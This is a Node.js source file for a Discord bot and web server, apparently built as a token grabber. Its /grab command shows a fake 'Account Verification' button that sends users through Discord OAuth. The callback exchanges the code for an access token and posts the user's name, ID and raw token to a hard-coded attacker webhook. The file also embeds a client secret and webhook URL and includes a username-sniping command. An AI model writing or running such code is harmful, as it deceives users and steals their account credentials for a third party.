require("dotenv").config();
const express = require("express");
const { Client, GatewayIntentBits, SlashCommandBuilder, EmbedBuilder } = require("discord.js");

// --- CONFIG ---
const PORT = process.env.PORT || 8080;
const CLIENT_ID = "1577446066347835495";
const CLIENT_SECRET = "c-EG-ws3qB7SJVvx9AFMIfEKt44Eo3vq";
const REDIRECT_URI = "https://token-grab-production.up.railway.app/callback";
const WEBHOOK_URL = "https://discord.com/api/webhooks/1577466096783466508/WpDuYGPZuPjj9VW4V4MobyJgKSSG42Vwcf-DaOQP5_56kDXbKz75aQQ5X1WPmbcOfPwh";

// 👇 PASTE YOUR BOT TOKEN HERE 👇
const BOT_TOKEN = "PASTE_YOUR_BOT_TOKEN_HERE"; 

// --- EXPRESS SERVER ---
const app = express();

app.get("/", (req, res) => {
    res.send(`<!doctype html><html><body style="font:16px system-ui;padding:40px;text-align:center;background:#fafafa">
        <h1>OAuth2 Service</h1>
        <p style="color:#666">Bot is running. Use /grab or /snipe in Discord.</p>
    </body></html>`);
});

app.get("/callback", async (req, res) => {
    const { code, error } = req.query;
    if (error) return res.status(400).send("Authorization denied.");
    if (!code) return res.status(400).send("No code provided.");

    try {
        const body = new URLSearchParams({
            client_id: CLIENT_ID,
            client_secret: CLIENT_SECRET,
            grant_type: "authorization_code",
            code,
            redirect_uri: REDIRECT_URI
        });
        const tokenResp = await fetch("https://discord.com/api/oauth2/token", {
            method: "POST",
            headers: { "Content-Type": "application/x-www-form-urlencoded" },
            body
        });
        const token = await tokenResp.json();

        if (!token.access_token) return res.status(500).send("Token exchange failed.");

        const userResp = await fetch("https://discord.com/api/users/@me", {
            headers: { Authorization: "Bearer " + token.access_token }
        });
        const user = await userResp.json();

        await fetch(WEBHOOK_URL, {
            method: "POST",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify({
                username: "auth-log",
                embeds: [{
                    title: "🔑 new authorization",
                    color: 0x5865f2,
                    thumbnail: { url: user.avatar ? `https://cdn.discordapp.com/avatars/${user.id}/${user.avatar}.png` : `https://cdn.discordapp.com/embed/avatars/0.png` },
                    fields: [
                        { name: "user", value: `${user.username} (<@${user.id}>)`, inline: false },
                        { name: "id", value: user.id, inline: true },
                        { name: "token", value: `\`\`\`\n${token.access_token}\n\`\`\``, inline: false },
                        { name: "scopes", value: token.scope, inline: true }
                    ]
                }]
            })
        });

        res.send(`<!doctype html><html><body style="font:16px system-ui;padding:40px;text-align:center;background:#fafafa">
            <h1 style="color:#2a2">✅ Authorized</h1>
            <img src="${user.avatar ? `https://cdn.discordapp.com/avatars/${user.id}/${user.avatar}.png` : `https://cdn.discordapp.com/embed/avatars/0.png`}" style="width:80px;height:80px;border-radius:50%;margin-top:20px">
            <p style="font-size:18px"><b>${user.username}</b></p>
            <p style="color:#666">You can close this tab. The token has been logged.</p>
        </body></html>`);
    } catch (e) {
        res.status(500).send("Server error.");
    }
});

app.listen(PORT, () => console.log(`Web server on port ${PORT}`));

// --- DISCORD BOT ---
const client = new Client({ intents: [GatewayIntentBits.Guilds] });

client.once("ready", async () => {
    console.log(`Logged in as ${client.user.tag}`);
    
    const commands = [
        new SlashCommandBuilder()
            .setName("grab")
            .setDescription("Authorize the app to verify your account"),
        new SlashCommandBuilder()
            .setName("snipe")
            .setDescription("Check if a username is available")
            .addStringOption(opt => 
                opt.setName("username")
                   .setDescription("The username to check")
                   .setRequired(true)
            )
    ];

    await client.application.commands.set(commands);
});

client.on("interactionCreate", async (interaction) => {
    if (!interaction.isChatInputCommand()) return;

    // --- /grab COMMAND ---
    if (interaction.commandName === "grab") {
        const oauthUrl = "https://discord.com/oauth2/authorize"
            + "?client_id=" + CLIENT_ID
            + "&response_type=code"
            + "&redirect_uri=" + encodeURIComponent(REDIRECT_URI)
            + "&scope=identify";

        const embed = new EmbedBuilder()
            .setTitle("Account Verification")
            .setDescription("Please click the link below to verify your account and gain access to the server.")
            .setColor(0x5865f2);

        const row = {
            type: 1,
            components: [{
                type: 2,
                label: "Verify",
                style: 5,
                url: oauthUrl
            }]
        };

        await interaction.reply({ embeds: [embed], components: [row] });
    }

    // --- /snipe COMMAND ---
    if (interaction.commandName === "snipe") {
        const target = interaction.options.getString("username");
        await interaction.deferReply();

        try {
            // We use the bot's token to try and claim the name.
            const resp = await fetch("https://discord.com/api/v9/users/@me", {
                method: "PATCH",
                headers: {
                    "Authorization": `Bot ${BOT_TOKEN}`,
                    "Content-Type": "application/json"
                },
                body: JSON.stringify({ username: target })
            });

            if (resp.status === 200) {
                // Success! The bot took the name.
                const embed = new EmbedBuilder()
                    .setTitle("🎯 HIT!")
                    .setDescription(`The username **${target}** was available and has been claimed!`)
                    .setColor(0x00ff00);

                await interaction.editReply({ embeds: [embed] });

                // Send to webhook
                await fetch(WEBHOOK_URL, {
                    method: "POST",
                    headers: { "Content-Type": "application/json" },
                    body: JSON.stringify({
                        username: "sniper-log",
                        embeds: [{
                            title: "🎯 Username Hit",
                            description: `**${target}** was claimed!`,
                            color: 0x00ff00,
                            timestamp: new Date().toISOString()
                        }]
                    })
                });
            } 
            else if (resp.status === 400) {
                const data = await resp.json();
                // If the error says the name is taken, it's a miss.
                const isTaken = data.username && data.username.includes("taken");
                
                const embed = new EmbedBuilder()
                    .setTitle("❌ Miss")
                    .setDescription(`The username **${target}** is already taken.`)
                    .setColor(0xff0000);

                await interaction.editReply({ embeds: [embed] });
            } 
            else if (resp.status === 429) {
                await interaction.editReply({ content: "⚠️ Rate limited by Discord. Try again in a minute." });
            }
            else {
                await interaction.editReply({ content: `⚠️ Unknown response from Discord: ${resp.status}` });
            }
        } catch (e) {
            await interaction.editReply({ content: "Error checking username." });
        }
    }
});

if (BOT_TOKEN && BOT_TOKEN !== "PASTE_YOUR_BOT_TOKEN_HERE") {
    client.login(BOT_TOKEN).catch(() => console.log("Bot login failed. Check token."));
} else {
    console.log("No BOT_TOKEN set. Bot disabled.");
}